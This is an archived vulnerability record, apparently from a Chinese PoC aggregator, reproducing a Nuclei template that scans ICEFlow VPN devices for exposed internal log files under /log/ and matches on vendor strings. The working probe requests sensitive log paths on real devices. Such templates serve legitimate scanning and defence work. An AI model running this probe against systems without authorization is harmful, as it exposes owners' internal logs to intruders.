---
title: 'iceflow-vpn-disclosure: ICEFlow VPN Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: ICEFlow VPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/iceflow-vpn-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/LUE620kN85lTgEpHzjESQqC4Q35TXRz9IetLsuUduXrcghmbAB6TWegZQtC6ihM9yVzsaOZA2E8g0nEtIw
references:
- https://gist.github.com/pikpikcu
- https://github.com/pikpikcu/my-nuclei-templates
- http://www.iceflow.cn/en/products/vpn.html
- https://github.com/SleepingBag945/dddd
- https://github.com/FDlucifer/firece-fish
---

# iceflow-vpn-disclosure: ICEFlow VPN Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LUE620kN85lTgEpHzjESQqC4Q35TXRz9IetLsuUduXrcghmbAB6TWegZQtC6ihM9yVzsaOZA2E8g0nEtIw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：ICEFlow VPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ICEFlow VPN internal log file is exposed.

## PoC

```yaml
id: iceflow-vpn-disclosure

info:
  name: ICEFlow VPN Disclosure
  author: pikpikcu
  severity: low
  description: ICEFlow VPN internal log file is exposed.
  metadata:
    max-request: 8
  tags: exposure,files,iceflow,logs,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/log/system.log"
      - "{{BaseURL}}/log/vpn.log"
      - "{{BaseURL}}/log/access.log"
      - "{{BaseURL}}/log/warn.log"
      - "{{BaseURL}}/log/error.log"
      - "{{BaseURL}}/log/debug.log"
      - "{{BaseURL}}/log/mobile.log"
      - "{{BaseURL}}/log/firewall.log"

    max-size: 2048

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'ICEFLOW VPN:'
          - 'ICEFLOW SYSTEM'
          - 'ICEFLOW'
        part: body
        condition: or

      - type: status
        status:
          - 200

      - type: word
        words:
          - "text/plain"
          - 'ICEFLOW'
        part: header
        condition: and
# digest: 4a0a00473045022100d9d40e170db27f67863d5654b88de60b27403873fa87dc22f416df12acf4501202205e3d0802c003fd890521c9aa7dd3a80970bd46d3dbfdda48b821ecb504cd3107:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_iceflow-vpn-disclosure-iceflow-vpn-disclosure.yaml`](../../pocs/2025/2025_iceflow-vpn-disclosure-iceflow-vpn-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/iceflow-vpn-disclosure.yaml
- https://gist.github.com/pikpikcu
- https://github.com/pikpikcu/my-nuclei-templates
- http://www.iceflow.cn/en/products/vpn.html
- https://github.com/SleepingBag945/dddd
- https://github.com/FDlucifer/firece-fish
